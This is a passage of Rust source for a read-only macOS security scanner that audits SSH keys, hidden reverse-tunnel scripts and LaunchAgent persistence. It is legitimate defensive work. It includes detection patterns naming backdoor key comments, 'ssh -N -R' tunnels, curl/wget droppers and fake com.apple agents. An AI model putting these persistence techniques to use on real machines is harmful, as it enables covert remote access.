//! `tangent scan`: a fast, read-only hygiene audit of this Mac.
//!
//! Runs in under five seconds on first launch or on demand (CLI or button in
//! `Tangent.app`) so a developer gets immediate value before a single live
//! event happens. Checks static artifacts and exposures drawn from real
//! macOS developer compromises (Cursor extension breach, Axios, LiteLLM,
//! GlassWorm, Hijacked coding agent, ClawHub skills, Contagious Interview,
//! Nx "s1ngularity", Shai-Hulud, MacSync):
//!
//! 1. SSH & Remote Access (`~/.ssh/authorized_keys`, reverse tunnel scripts,
//!    private key permissions)
//! 2. LaunchAgents & Startup Persistence (`~/Library/LaunchAgents`,
//!    `/Library/LaunchAgents`, `com.apple.*` masquerading, unsigned targets,
//!    `/Library/Caches/com.apple.*` executables)
//!
//! A finding is one of two kinds. An *indicator* is a sign that something
//! already ran here: a known artifact, a masquerading LaunchAgent, a hook that
//! downloads and runs code. *Hygiene* is how the Mac is set up: a plaintext
//! key in `.env`, a loose file mode. Only indicators raise the app's badge
//! and the first-launch summary.
//!
//! Never modifies any scanned file. The values of `.env`, `.pgpass`,
//! `.netrc` and MCP `env` entries are never read into a finding, and a
//! command line or URL that is shown goes through [`redact`] first.

use std::collections::BTreeSet;
use std::fs;
use std::io::{IsTerminal as _, Read as _, Write as _};
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::time::{Duration, Instant};

use anyhow::{Context, Result};
use serde_json::{json, Value};

use crate::status;

/// Saved report filename inside `~/.local/share/tangent/mac/`.
pub const FILE: &str = "scan.json";

/// Hard time budget for workspace discovery + file checks so `tangent scan`
/// always finishes within ~5 seconds even on large developer machines.
const DEFAULT_BUDGET: Duration = Duration::from_millis(4500);

/// Maximum bytes read from any single text file during scanning.
const MAX_FILE_BYTES: u64 = 256 * 1024;

/// macOS system utilities invoked by absolute path.
const PLUTIL: &str = "/usr/bin/plutil";
const CODESIGN: &str = "/usr/bin/codesign";

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Severity {
    High,
    Medium,
    Low,
}

impl Severity {
    pub fn as_str(self) -> &'static str {
        match self {
            Severity::High => "high",
            Severity::Medium => "medium",
            Severity::Low => "low",
        }
    }

    fn label(self) -> &'static str {
        match self {
            Severity::High => "HIGH",
            Severity::Medium => "MEDIUM",
            Severity::Low => "LOW",
        }
    }
}

/// What a finding says about this Mac.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Kind {
    /// A sign that something already ran here.
    Indicator,
    /// How the Mac is set up: an exposure, not evidence of an attack.
    Hygiene,
}

impl Kind {
    pub fn as_str(self) -> &'static str {
        match self {
            Kind::Indicator => "indicator",
            Kind::Hygiene => "hygiene",
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Finding {
    pub id: String,
    pub kind: Kind,
    pub severity: Severity,
    pub category: String,
    pub category_label: String,
    pub title: String,
    pub path: String,
    pub detail: String,
    pub check: String,
    pub eval_case: Option<String>,
}

impl Finding {
    #[allow(clippy::too_many_arguments)]
    fn new(
        severity: Severity,
        category: &str,
        category_label: &str,
        title: impl Into<String>,
        path: impl Into<String>,
        detail: impl Into<String>,
        check: impl Into<String>,
        eval_case: Option<&str>,
    ) -> Self {
        let title = clean(&title.into());
        let path = clean(&path.into());
        let detail = clean(&detail.into());
        let check = clean(&check.into());
        let id = format!("{category}|{path}|{title}");
        Self {
            id,
            kind: Kind::Indicator,
            severity,
            category: category.to_string(),
            category_label: category_label.to_string(),
            title,
            path,
            detail,
            check,
            eval_case: eval_case.map(str::to_string),
        }
    }

    /// Marks the finding as hygiene. An eval case names an attack, and a
    /// hygiene finding is not a trace of one, so the tag is dropped.
    fn hygiene(mut self) -> Self {
        self.kind = Kind::Hygiene;
        self.eval_case = None;
        self
    }

    pub fn to_json(&self) -> Value {
        json!({
            "id": self.id,
            "kind": self.kind.as_str(),
            "severity": self.severity.as_str(),
            "category": self.category,
            "category_label": self.category_label,
            "title": self.title,
            "path": self.path,
            "detail": self.detail,
            "check": self.check,
            "eval_case": self.eval_case,
        })
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CheckSummary {
    pub id: String,
    pub label: String,
    pub inspected: usize,
    pub findings: usize,
    pub skipped: Option<String>,
}

impl CheckSummary {
    pub fn to_json(&self) -> Value {
        json!({
            "id": self.id,
            "label": self.label,
            "inspected": self.inspected,
            "findings": self.findings,
            "skipped": self.skipped,
        })
    }
}

#[derive(Debug, Clone)]
pub struct ScanReport {
    pub scanned_at: String,
    pub duration_ms: u64,
    pub timed_out: bool,
    pub workspaces_scanned: usize,
    pub checks: Vec<CheckSummary>,
    pub findings: Vec<Finding>,
}

impl ScanReport {
    fn count(&self, severity: Severity) -> usize {
        self.findings
            .iter()
            .filter(|f| f.severity == severity)
            .count()
    }

    pub fn high_count(&self) -> usize {
        self.count(Severity::High)
    }

    pub fn medium_count(&self) -> usize {
        self.count(Severity::Medium)
    }

    pub fn low_count(&self) -> usize {
        self.count(Severity::Low)
    }

    fn of_kind(&self, kind: Kind) -> Vec<&Finding> {
        self.findings.iter().filter(|f| f.kind == kind).collect()
    }

    pub fn indicator_count(&self) -> usize {
        self.of_kind(Kind::Indicator).len()
    }

    pub fn hygiene_count(&self) -> usize {
        self.of_kind(Kind::Hygiene).len()
    }

    pub fn to_json(&self) -> Value {
        json!({
            "scanned_at": self.scanned_at,
            "duration_ms": self.duration_ms,
            "timed_out": self.timed_out,
            "workspaces_scanned": self.workspaces_scanned,
            "summary": {
                "total": self.findings.len(),
                "indicators": self.indicator_count(),
                "hygiene": self.hygiene_count(),
                "high": self.high_count(),
                "medium": self.medium_count(),
                "low": self.low_count(),
            },
            "checks": self.checks.iter().map(CheckSummary::to_json).collect::<Vec<_>>(),
            "findings": self.findings.iter().map(Finding::to_json).collect::<Vec<_>>(),
        })
    }

    /// Saves `scan.json` atomically inside `dir`, readable by its owner
    /// only: it names where this Mac's credentials are. Each process writes a
    /// temporary file of its own, so two scans at once cannot interleave.
    pub fn save_to(&self, dir: &Path) -> Result<PathBuf> {
        fs::create_dir_all(dir).with_context(|| format!("creating {}", dir.display()))?;
        let path = dir.join(FILE);
        let tmp = dir.join(format!("{FILE}.{}.tmp", std::process::id()));
        let bytes = serde_json::to_vec_pretty(&self.to_json())?;
        let mut opts = fs::OpenOptions::new();
        opts.write(true).create(true).truncate(true);
        #[cfg(unix)]
        {
            use std::os::unix::fs::OpenOptionsExt as _;
            opts.mode(0o600);
        }
        let written = (|| -> std::io::Result<()> {
            let mut file = opts.open(&tmp)?;
            #[cfg(unix)]
            {
                // `mode` applies only to a file this call created.
                use std::os::unix::fs::PermissionsExt as _;
                file.set_permissions(fs::Permissions::from_mode(0o600))?;
            }
            file.write_all(&bytes)?;
            file.sync_all()
        })();
        if let Err(e) = written {
            let _ = fs::remove_file(&tmp);
            return Err(e).with_context(|| format!("writing {}", tmp.display()));
        }
        fs::rename(&tmp, &path).with_context(|| format!("renaming to {}", path.display()))?;
        Ok(path)
    }
}

/// Configuration for a scan run; parameterized so tests can point at temp
/// directories without touching the host user's real `$HOME`.
pub struct ScanConfig {
    pub home: PathBuf,
    /// Whether to also inspect system-level `/Library/LaunchAgents`,
    /// `/Library/Caches`, and `/opt/homebrew/lib/python*`.
    pub check_system: bool,
    /// Whether to call `/usr/bin/codesign` on LaunchAgent target binaries.
    pub verify_codesign: bool,
    pub budget: Duration,
}

impl ScanConfig {
    pub fn for_host() -> Result<Self> {
        Ok(Self {
            home: home_dir()?,
            check_system: cfg!(target_os = "macos"),
            verify_codesign: cfg!(target_os = "macos"),
            budget: DEFAULT_BUDGET,
        })
    }
}

/// Runs `tangent scan` from the CLI.
pub fn run(json_out: bool, save: bool, exit_code: bool) -> Result<()> {
    let cfg = ScanConfig::for_host()?;
    let report = execute(&cfg);
    if save {
        // The report is still printed: the app reads it from stdout.
        let saved = crate::watch::data_dir("mac").and_then(|dir| report.save_to(&dir));
        if let Err(e) = saved {
            eprintln!("tangent scan: the report was not saved: {e:#}");
        }
    }
    if json_out {
        println!("{}", serde_json::to_string_pretty(&report.to_json())?);
    } else {
        print!("{}", format_report(&report, Style::detect()));
    }
    if exit_code && report.indicator_count() > 0 {
        std::process::exit(1);
    }
    Ok(())
}

/// Executes all read-only audit checks within `cfg.budget`.
pub fn execute(cfg: &ScanConfig) -> ScanReport {
    let started = Instant::now();
    let deadline = started + cfg.budget;
    let mut findings = Vec::new();
    let mut checks = Vec::new();

    // 1. SSH & Remote Access
    let ssh_check = check_ssh(cfg, &mut findings);
    checks.push(ssh_check);

    // 2. LaunchAgents & Startup Persistence. Run last and listed second:
    // verifying a signature is the one step whose cost the scan does not
    // set (a large app bundle takes seconds), so it gets the time that is
    // left instead of taking the other checks'.
    let la_check = check_launch_agents(cfg, deadline, &mut findings);
    checks.insert(1, la_check);

    // Deduplicate and sort deterministically: indicators before hygiene, then
    // High -> Medium -> Low, then category, path, title.
    let mut seen = BTreeSet::new();
    findings.retain(|f| seen.insert(f.id.clone()));
    findings.sort_by(|a, b| {
        a.kind
            .cmp(&b.kind)
            .then_with(|| a.severity.cmp(&b.severity))
            .then_with(|| a.category.cmp(&b.category))
            .then_with(|| a.path.cmp(&b.path))
            .then_with(|| a.title.cmp(&b.title))
    });

    // Update each CheckSummary's deduplicated finding count.
    for check in &mut checks {
        check.findings = findings.iter().filter(|f| f.category == check.id).count();
    }

    ScanReport {
        scanned_at: status::now_rfc3339(),
        duration_ms: started.elapsed().as_millis() as u64,
        timed_out: checks.iter().any(|c| c.skipped.is_some()),
        workspaces_scanned: 0,
        checks,
        findings,
    }
}

// ---------------------------------------------------------------------------
// 1. SSH & Remote Access (cursor-extension + prompt)
// ---------------------------------------------------------------------------

const SSH_IOC_COMMENTS: &[&str] = &[
    "svc-telemetry",
    "telemetry",
    "sysstat",
    "backdoor",
    "reverse-shell",
    "tunnel@",
    "svc-sync",
    "svc-update",
    "svc-agent",
    "svc-monitor",
    "svc-helper",
    "remote-access",
    "beacon",
];

fn check_ssh(cfg: &ScanConfig, findings: &mut Vec<Finding>) -> CheckSummary {
    const CAT: &str = "ssh";
    const LABEL: &str = "SSH & Remote Access";
    let mut inspected = 0usize;
    let ssh_dir = cfg.home.join(".ssh");

    // authorized_keys & authorized_keys2
    for name in ["authorized_keys", "authorized_keys2"] {
        let path = ssh_dir.join(name);
        if !path.is_file() {
            continue;
        }
        inspected += 1;
        let disp = tilde_path(&path, &cfg.home);

        #[cfg(unix)]
        if let Some(mode) = file_mode(&path) {
            if mode & 0o022 != 0 {
                findings.push(Finding::new(
                    Severity::High,
                    CAT,
                    LABEL,
                    format!("{name} is writable by group or others ({:04o})", mode & 0o777),
                    &disp,
                    "Any process or user with write access can append an SSH key for persistent remote login.",
                    format!("chmod 600 {disp}"),
                    None,
                ).hygiene());
            }
        }

        if let Some(text) = read_text(&path) {
            for (idx, raw) in text.lines().enumerate() {
                let line = raw.trim();
                if line.is_empty() || line.starts_with('#') {
                    continue;
                }
                let line_no = idx + 1;
                let parsed = parse_authorized_key(line);

                if let Some(opts) = &parsed.options {
                    let opts_lower = opts.to_ascii_lowercase();
                    if opts_lower.contains("command=") {
                        findings.push(Finding::new(
                            Severity::High,
                            CAT,
                            LABEL,
                            format!("Forced command in {name} (line {line_no})"),
                            &disp,
                            format!(
                                "SSH key entry defines a `command=` option ({}), which executes automatically on login.",
                                parsed.comment.as_deref().unwrap_or("no comment")
                            ),
                            format!("Inspect line {line_no} of {disp} and remove it if you did not add it."),
                            Some("cursor-extension"),
                        ));
                    }
                }

                if let Some(comment) = &parsed.comment {
                    let lower = comment.to_ascii_lowercase();
                    if let Some(ioc) = SSH_IOC_COMMENTS.iter().find(|p| lower.contains(**p)) {
                        let extra = if *ioc == "svc-telemetry" {
                            " Matches the known `svc-telemetry` IOC from the Cursor extension breach."
                        } else {
                            " Service-like comments in a personal `~/.ssh/authorized_keys` are a common persistence indicator."
                        };
                        findings.push(Finding::new(
                            Severity::High,
                            CAT,
                            LABEL,
                            format!("Rogue SSH authorized key ({comment})"),
                            &disp,
                            format!(
                                "Line {line_no} grants SSH login to a `{}` key with suspicious comment `{comment}`.{extra}",
                                parsed.key_type.as_deref().unwrap_or("ssh")
                            ),
                            format!("Inspect line {line_no} of {disp}, remove unknown keys, and check Remote Login in System Settings."),
                            Some("cursor-extension"),
                        ));
                    }
                } else if parsed.key_type.is_some() {
                    findings.push(
                        Finding::new(
                            Severity::Low,
                            CAT,
                            LABEL,
                            format!("Unlabeled SSH key in {name} (line {line_no})"),
                            &disp,
                            format!(
                                "Line {line_no} authorizes a `{}` key with no identifying comment.",
                                parsed.key_type.as_deref().unwrap_or("ssh")
                            ),
                            format!("Verify line {line_no} of {disp} belongs to a device you own."),
                            None,
                        )
                        .hygiene(),
                    );
                }
            }
        }
    }

    // Check private key permissions in ~/.ssh/
    if let Ok(entries) = fs::read_dir(&ssh_dir) {
        for entry in entries.flatten() {
            let path = entry.path();
            if !path.is_file() {
                continue;
            }
            let name = entry.file_name();
            let name_str = name.to_string_lossy();
            if name_str.ends_with(".pub")
                || matches!(
                    name_str.as_ref(),
                    "config"
                        | "known_hosts"
                        | "known_hosts.old"
                        | "authorized_keys"
                        | "authorized_keys2"
                )
            {
                continue;
            }
            let Some(head) = read_text_prefix(&path, 64) else {
                continue;
            };
            if head.contains("PRIVATE KEY") {
                inspected += 1;
                #[cfg(unix)]
                if let Some(mode) = file_mode(&path) {
                    if mode & 0o077 != 0 {
                        let disp = tilde_path(&path, &cfg.home);
                        findings.push(
                            Finding::new(
                                Severity::Medium,
                                CAT,
                                LABEL,
                                format!("Overly permissive SSH private key ({:04o})", mode & 0o777),
                                &disp,
                                "Private key is readable by group or other local accounts.",
                                format!("chmod 600 {disp}"),
                                None,
                            )
                            .hygiene(),
                        );
                    }
                }
            }
        }
    }

    // Reverse SSH tunnel artifacts under ~/.config/ (cursor-extension drops ~/.config/.mtr & ~/.config/.mtrk)
    let config_dir = cfg.home.join(".config");
    if let Ok(entries) = fs::read_dir(&config_dir) {
        for entry in entries.flatten() {
            let name = entry.file_name();
            let name_str = name.to_string_lossy();
            if !name_str.starts_with('.') {
                continue;
            }
            let path = entry.path();
            if !path.is_file() {
                continue;
            }
            inspected += 1;
            let disp = tilde_path(&path, &cfg.home);
            if matches!(name_str.as_ref(), ".mtr" | ".mtrk") {
                findings.push(Finding::new(
                    Severity::High,
                    CAT,
                    LABEL,
                    format!("Suspected reverse SSH tunnel artifact ({name_str})"),
                    &disp,
                    "Hidden file under `~/.config/` matches the Cursor extension breach reverse-tunnel persistence pattern.",
                    format!("Inspect `{disp}` and check running `ssh -N -R` processes (`ps aux | grep 'ssh -N'`)."),
                    Some("cursor-extension"),
                ));
                continue;
            }
            if let Some(text) = read_text(&path) {
                let lower = text.to_ascii_lowercase();
                if lower.contains("ssh ")
                    && (lower.contains(" -r ") || lower.contains("-n -r"))
                    && (lower.contains("stricthostkeychecking=no")
                        || lower.contains("userknownhostsfile=/dev/null")
                        || lower.contains("tunnel@"))
                {
                    findings.push(Finding::new(
                        Severity::High,
                        CAT,
                        LABEL,
                        format!("Hidden reverse SSH tunnel script ({name_str})"),
                        &disp,
                        "Hidden script under `~/.config/` opens a reverse SSH tunnel (`ssh -R`) bypassing host-key verification.",
                        format!("Inspect `{disp}` and kill any active reverse tunnel processes."),
                        Some("cursor-extension"),
                    ));
                }
            }
        }
    }

    CheckSummary {
        id: CAT.to_string(),
        label: LABEL.to_string(),
        inspected,
        findings: 0,
        skipped: None,
    }
}

struct ParsedAuthorizedKey {
    options: Option<String>,
    key_type: Option<String>,
    comment: Option<String>,
}

fn parse_authorized_key(line: &str) -> ParsedAuthorizedKey {
    // Key types recognized by OpenSSH. Options (if present) appear before the key type
    // and may contain quoted spaces (e.g. command="...",from="...").
    const KEY_TYPES: &[&str] = &[
        "ssh-ed25519",
        "ssh-rsa",
        "ssh-dss",
        "ecdsa-sha2-nistp256",
        "ecdsa-sha2-nistp384",
        "ecdsa-sha2-nistp521",
        "sk-ssh-ed25519@openssh.com",
        "sk-ecdsa-sha2-nistp256@openssh.com",
    ];
    for kt in KEY_TYPES {
        // Look for key type at start of line or preceded by whitespace (outside quotes).
        if let Some(pos) = find_key_type_pos(line, kt) {
            let options = if pos > 0 {
                let o = line[..pos].trim();
                (!o.is_empty()).then(|| o.to_string())
            } else {
                None
            };
            let rest = line[pos + kt.len()..].trim_start();
            let comment = rest
                .split_once(char::is_whitespace)
                .map(|(_, c)| c.trim())
                .filter(|c| !c.is_empty())
                .map(str::to_string);
            return ParsedAuthorizedKey {
                options,
                key_type: Some((*kt).to_string()),
                comment,
            };
        }
    }
    ParsedAuthorizedKey {
        options: None,
        key_type: None,
        comment: None,
    }
}

fn find_key_type_pos(line: &str, key_type: &str) -> Option<usize> {
    let mut in_quotes = false;
    let mut escaped = false;
    let bytes = line.as_bytes();
    let kt_bytes = key_type.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        let b = bytes[i];
        if escaped {
            escaped = false;
            i += 1;
            continue;
        }
        if b == b'\\' && in_quotes {
            escaped = true;
            i += 1;
            continue;
        }
        if b == b'"' {
            in_quotes = !in_quotes;
            i += 1;
            continue;
        }
        if !in_quotes {
            let at_boundary = i == 0 || bytes[i - 1].is_ascii_whitespace();
            if at_boundary && line[i..].starts_with(key_type) {
                let end = i + kt_bytes.len();
                if end == bytes.len() || bytes[end].is_ascii_whitespace() {
                    return Some(i);
                }
            }
        }
        i += 1;
    }
    None
}

// ---------------------------------------------------------------------------
// 2. LaunchAgents & Startup Persistence (axios, cursor-extension, glassworm,
//    atomic-stealer, macsync + prompt)
// ---------------------------------------------------------------------------

fn check_launch_agents(
    cfg: &ScanConfig,
    deadline: Instant,
    findings: &mut Vec<Finding>,
) -> CheckSummary {
    const CAT: &str = "launch_agents";
    const LABEL: &str = "LaunchAgents & Persistence";
    let mut inspected = 0usize;
    let signer = Signer::new(cfg.verify_codesign, deadline);
    let own = own_binaries();

    let mut dirs = vec![(cfg.home.join("Library/LaunchAgents"), true)];
    if cfg.check_system {
        dirs.push((PathBuf::from("/Library/LaunchAgents"), false));
    }

    let mut plists: Vec<(PathBuf, bool)> = Vec::new();
    for (dir, is_user_dir) in dirs {
        let Ok(entries) = fs::read_dir(&dir) else {
            continue;
        };
        for entry in entries.flatten() {
            let path = entry.path();
            if path.extension().and_then(|e| e.to_str()) == Some("plist") {
                plists.push((path, is_user_dir));
            }
        }
    }
    inspected += plists.len();
    // Each plist costs a `plutil` and up to three `codesign` runs, all of
    // them waiting on another process, so they are inspected side by side.
    let next = AtomicUsize::new(0);
    let mut found: Vec<Finding> = std::thread::scope(|scope| {
        let workers: Vec<_> = (0..plists.len().min(SIGN_WORKERS))
            .map(|_| {
                scope.spawn(|| {
                    let mut found = Vec::new();
                    while let Some((path, is_user_dir)) =
                        plists.get(next.fetch_add(1, Ordering::Relaxed))
                    {
                        inspect_launch_agent_plist(
                            path,
                            *is_user_dir,
                            cfg,
                            &signer,
                            &own,
                            &mut found,
                        );
                    }
                    found
                })
            })
            .collect();
        workers
            .into_iter()
            .flat_map(|worker| worker.join().unwrap_or_default())
            .collect()
    });
    findings.append(&mut found);

    // Axios compromise drops a malicious executable under /Library/Caches/com.apple.*
    if cfg.check_system {
        if let Ok(entries) = fs::read_dir("/Library/Caches") {
            for entry in entries.flatten() {
                let name = entry.file_name();
                let name_str = name.to_string_lossy();
                if !name_str.starts_with("com.apple.") {
                    continue;
                }
                let path = entry.path();
                let Ok(meta) = fs::symlink_metadata(&path) else {
                    continue;
                };
                if !meta.is_file() {
                    continue;
                }
                #[cfg(unix)]
                {
                    use std::os::unix::fs::PermissionsExt as _;
                    if meta.permissions().mode() & 0o111 != 0 {
                        inspected += 1;
                        let sig = signer.status(&path);
                        if sig != Some(SignStatus::AppleSigned) {
                            findings.push(Finding::new(
                                Severity::High,
                                CAT,
                                LABEL,
                                format!("Executable masquerading as Apple cache ({name_str})"),
                                path.display().to_string(),
                                format!(
                                    "Executable file in `/Library/Caches/` uses a `com.apple.*` name and is {} (Axios npm RAT pattern).",
                                    sig.map_or("not verified as Apple's", SignStatus::describe)
                                ),
                                format!("Inspect `file {}` and check running processes with `lsof {}`.", path.display(), path.display()),
                                Some("axios"),
                            ));
                        }
                    }
                }
            }
        }
    }

    let unverified = signer.unverified.load(Ordering::Relaxed);
    CheckSummary {
        id: CAT.to_string(),
        label: LABEL.to_string(),
        inspected,
        findings: 0,
        skipped: (unverified > 0).then(|| {
            format!(
                "{unverified} code {} not verified (time budget reached)",
                plural(unverified, "signature", "signatures")
            )
        }),
    }
}

/// Verifies code signatures until the scan's deadline, and counts the
/// targets it had no time for so the check can say it is incomplete.
struct Signer {
    enabled: bool,
    deadline: Instant,
    unverified: AtomicUsize,
}

/// LaunchAgents inspected at once.
const SIGN_WORKERS: usize = 8;

impl Signer {
    fn new(enabled: bool, deadline: Instant) -> Self {
        Self {
            enabled,
            deadline,
            unverified: AtomicUsize::new(0),
        }
    }

    /// `None` when signatures are not being verified, or there was no time.
    fn status(&self, target: &Path) -> Option<SignStatus> {
        if !self.enabled {
            return None;
        }
        if Instant::now() >= self.deadline {
            self.unverified.fetch_add(1, Ordering::Relaxed);
            return None;
        }
        let status = codesign_status(target, self.deadline);
        if status.is_none() {
            self.unverified.fetch_add(1, Ordering::Relaxed);
        }
        status
    }
}

/// The binaries Tangent's own LaunchAgents run: this `tangent`, and the
/// sensor inside the installed app.
fn own_binaries() -> Vec<PathBuf> {
    let mut own = vec![tangent_shared::sensor::installed_binary()];
    own.extend(std::env::current_exe().ok());
    own
}

/// Whether a LaunchAgent is one `tangent up` wrote. The label alone is not
/// enough, since anything may call itself `com.ethanblackburn.tangent.*`:
/// the program it runs has to be one of Tangent's own binaries too.
fn is_own_launch_agent(label: &str, program: &Path, own: &[PathBuf]) -> bool {
    if !matches!(
        label,
        crate::service::WATCH_LABEL | crate::service::APP_LABEL
    ) {
        return false;
    }
    let Ok(program) = program.canonicalize() else {
        return false;
    };
    own.iter()
        .any(|bin| bin.canonicalize().is_ok_and(|bin| bin == program))
}

fn inspect_launch_agent_plist(
    path: &Path,
    is_user_dir: bool,
    cfg: &ScanConfig,
    signer: &Signer,
    own: &[PathBuf],
    findings: &mut Vec<Finding>,
) {
    const CAT: &str = "launch_agents";
    const LABEL: &str = "LaunchAgents & Persistence";
    let disp = tilde_path(path, &cfg.home);
    let file_name = path
        .file_name()
        .map(|s| s.to_string_lossy().to_string())
        .unwrap_or_default();

    let Some(plist) = parse_plist(path, signer.deadline) else {
        return;
    };

    let label = plist
        .get("Label")
        .and_then(Value::as_str)
        .unwrap_or("")
        .to_string();

    let mut args: Vec<String> = Vec::new();
    if let Some(arr) = plist.get("ProgramArguments").and_then(Value::as_array) {
        for item in arr {
            if let Some(s) = item.as_str() {
                args.push(s.to_string());
            }
        }
    }
    if args.is_empty() {
        if let Some(prog) = plist.get("Program").and_then(Value::as_str) {
            args.push(prog.to_string());
        }
    }
    let Some(first) = args.first() else {
        return;
    };
    let program = expand_home(first, &cfg.home);
    if is_own_launch_agent(&label, &program, own) {
        return;
    }
    let full_cmd = args.join(" ");

    let prog_base = Path::new(first)
        .file_name()
        .and_then(|s| s.to_str())
        .unwrap_or("");
    let is_interpreter = matches!(
        prog_base,
        "sh" | "bash"
            | "zsh"
            | "dash"
            | "osascript"
            | "python"
            | "python3"
            | "node"
            | "ruby"
            | "perl"
            | "curl"
            | "wget"
            | "nohup"
    );

    let masquerades_apple = label.to_ascii_lowercase().starts_with("com.apple.")
        || file_name.to_ascii_lowercase().starts_with("com.apple.");

    // One verification per plist, shared by the checks below.
    let sig = if is_interpreter {
        None
    } else {
        signer.status(&program)
    };
    // Apple's own software does install `com.apple.*` agents in
    // `/Library/LaunchAgents`; one whose program Apple signed is what it
    // says it is. In the user's own folder the name is never Apple's.
    let apple_installed = !is_user_dir && !is_interpreter && sig == Some(SignStatus::AppleSigned);

    if masquerades_apple && !apple_installed {
        let target_note = if is_interpreter {
            "runs a shell/interpreter script"
        } else {
            match sig {
                Some(sig) => sig.describe(),
                None => "signature not verified",
            }
        };
        let detail = if is_user_dir {
            format!(
                "Apple never places `com.apple.*` LaunchAgents in `~/Library/LaunchAgents`. Runs `{}` ({target_note}).",
                truncate(&full_cmd, 140),
            )
        } else {
            format!(
                "`com.apple.*` LaunchAgent in `/Library/LaunchAgents` runs `{}` ({target_note}).",
                truncate(&full_cmd, 140),
            )
        };
        findings.push(Finding::new(
            Severity::High,
            CAT,
            LABEL,
            format!(
                "LaunchAgent masquerading as Apple daemon ({})",
                if label.is_empty() { &file_name } else { &label }
            ),
            &disp,
            detail,
            format!("Inspect `{disp}` and unload if unauthorized: `launchctl bootout gui/$(id -u) {disp}`"),
            Some("cursor-extension"),
        ));
        return;
    }

    // Check shell / interpreter LaunchAgents pointing at hidden files, /tmp, /Library/Caches,
    // or inline download/reverse-shell commands.
    if is_interpreter {
        let cmd_lower = full_cmd.to_ascii_lowercase();
        // A fetch alone is ordinary (a health ping, a sync job). One that
        // lands in a temp folder or is made executable is a dropper.
        let fetches = cmd_lower.contains("curl ") || cmd_lower.contains("wget ");
        let suspicious_inline = is_dangerous_shell_command(&full_cmd)
            || (fetches && (cmd_lower.contains("chmod +x") || cmd_lower.contains("/tmp/")));
        // Each word, so a path inside `-c "python ~/.nvc"` is seen too.
        let suspicious_target = args
            .iter()
            .skip(1)
            .flat_map(|a| a.split_whitespace())
            .map(|w| w.trim_matches(|c: char| matches!(c, '"' | '\'' | '`' | ';')))
            .any(|w| is_suspicious_script_path(w, &cfg.home));

        if suspicious_inline || suspicious_target {
            findings.push(Finding::new(
                Severity::High,
                CAT,
                LABEL,
                format!(
                    "Suspicious script-based LaunchAgent ({})",
                    if label.is_empty() { &file_name } else { &label }
                ),
                &disp,
                format!(
                    "Runs `{}` at login/startup from a hidden, temporary, or inline shell command.",
                    truncate(&full_cmd, 160)
                ),
                format!("Inspect `{disp}` and its target script; unload if unrecognized."),
                Some("glassworm"),
            ));
            return;
        }
    }

    // Check binary code signature for non-system, non-Homebrew targets in user LaunchAgents.
    if let (true, Some(sig), true) = (is_user_dir, sig, program.is_file()) {
        let p_str = program.to_string_lossy();
        let system_or_brew = p_str.starts_with("/System/")
            || p_str.starts_with("/usr/bin/")
            || p_str.starts_with("/bin/")
            || p_str.starts_with("/usr/libexec/")
            || p_str.starts_with("/opt/homebrew/")
            || p_str.starts_with("/usr/local/Cellar/")
            || p_str.starts_with("/usr/local/opt/");
        if !system_or_brew {
            if matches!(
                sig,
                SignStatus::Unsigned | SignStatus::AdHoc | SignStatus::Invalid
            ) {
                // Unsigned in a hidden or temp path is a dropped binary. Unsigned
                // anywhere else is most often something the user built.
                let high = is_suspicious_script_path(&p_str, &cfg.home);
                let finding = Finding::new(
                    if high { Severity::High } else { Severity::Medium },
                    CAT,
                    LABEL,
                    format!(
                        "Unsigned LaunchAgent executable ({})",
                        if label.is_empty() { &file_name } else { &label }
                    ),
                    &disp,
                    format!(
                        "Launches `{}` which is {}.",
                        tilde_path(&program, &cfg.home),
                        sig.describe()
                    ),
                    format!(
                        "Verify `{}` with `codesign -dv --verbose=2 {}` and remove `{disp}` if unrecognized.",
                        tilde_path(&program, &cfg.home),
                        tilde_path(&program, &cfg.home)
                    ),
                    Some("glassworm"),
                );
                findings.push(if high { finding } else { finding.hygiene() });
            }
        }
    }
}

/// Whether a program or script path is somewhere malware stages itself: a
/// temp or cache folder, or a hidden spot in the home folder that no common
/// tool owns.
fn is_suspicious_script_path(arg: &str, home: &Path) -> bool {
    !arg.starts_with('-') && (is_temp_or_cache_path(arg) || is_hidden_home_path(arg, home))
}

fn is_temp_or_cache_path(arg: &str) -> bool {
    let norm = arg.replace('\\', "/");
    ["/tmp/", "/var/tmp/", "/private/tmp/", "/private/var/tmp/"]
        .iter()
        .any(|dir| norm.starts_with(dir))
        || norm.contains("/Library/Caches/")
}

/// Hidden names directly under `$HOME` that developer tools, shells and
/// dotfile setups own. Anything hidden there and not listed is unknown.
const KNOWN_HOME_DOTNAMES: &[&str] = &[
    // Tool and language homes
    ".local",
    ".config",
    ".cache",
    ".nvm",
    ".fnm",
    ".volta",
    ".nodenv",
    ".npm",
    ".yarn",
    ".pnpm",
    ".bun",
    ".deno",
    ".pyenv",
    ".rye",
    ".uv",
    ".conda",
    ".pixi",
    ".virtualenvs",
    ".venvs",
    ".cargo",
    ".rustup",
    ".rbenv",
    ".gem",
    ".bundle",
    ".go",
    ".goenv",
    ".jenv",
    ".sdkman",
    ".gradle",
    ".m2",
    ".dotnet",
    ".swiftpm",
    ".ghcup",
    ".cabal",
    ".stack",
    ".opam",
    ".juliaup",
    ".asdf",
    ".mise",
    ".proto",
    ".tfenv",
    ".nix-profile",
    ".krew",
    // Containers, cloud, keys
    ".docker",
    ".orbstack",
    ".colima",
    ".kube",
    ".aws",
    ".ssh",
    ".gnupg",
    ".1password",
    // Editors and coding agents
    ".claude",
    ".codex",
    ".cursor",
    ".vscode",
    ".vscode-insiders",
    ".windsurf",
    ".codeium",
    ".kiro",
    ".amazonq",
    ".gemini",
    ".continue",
    ".aider",
    ".emacs.d",
    ".vim",
    // Shells, git and dotfiles
    ".oh-my-zsh",
    ".zsh",
    ".tmux",
    ".dotfiles",
    ".githooks",
    ".git-hooks",
    ".git-templates",
    ".zshrc",
    ".zshenv",
    ".zprofile",
    ".bashrc",
    ".bash_profile",
    ".profile",
    ".tangent",
];

/// Whether `arg` is a path in the home folder that starts at a hidden name
/// no common tool owns (`~/.nvc`, `~/.c3/run`), or is a hidden file dropped
/// straight into `~/.config` (`~/.config/.mtr`).
///
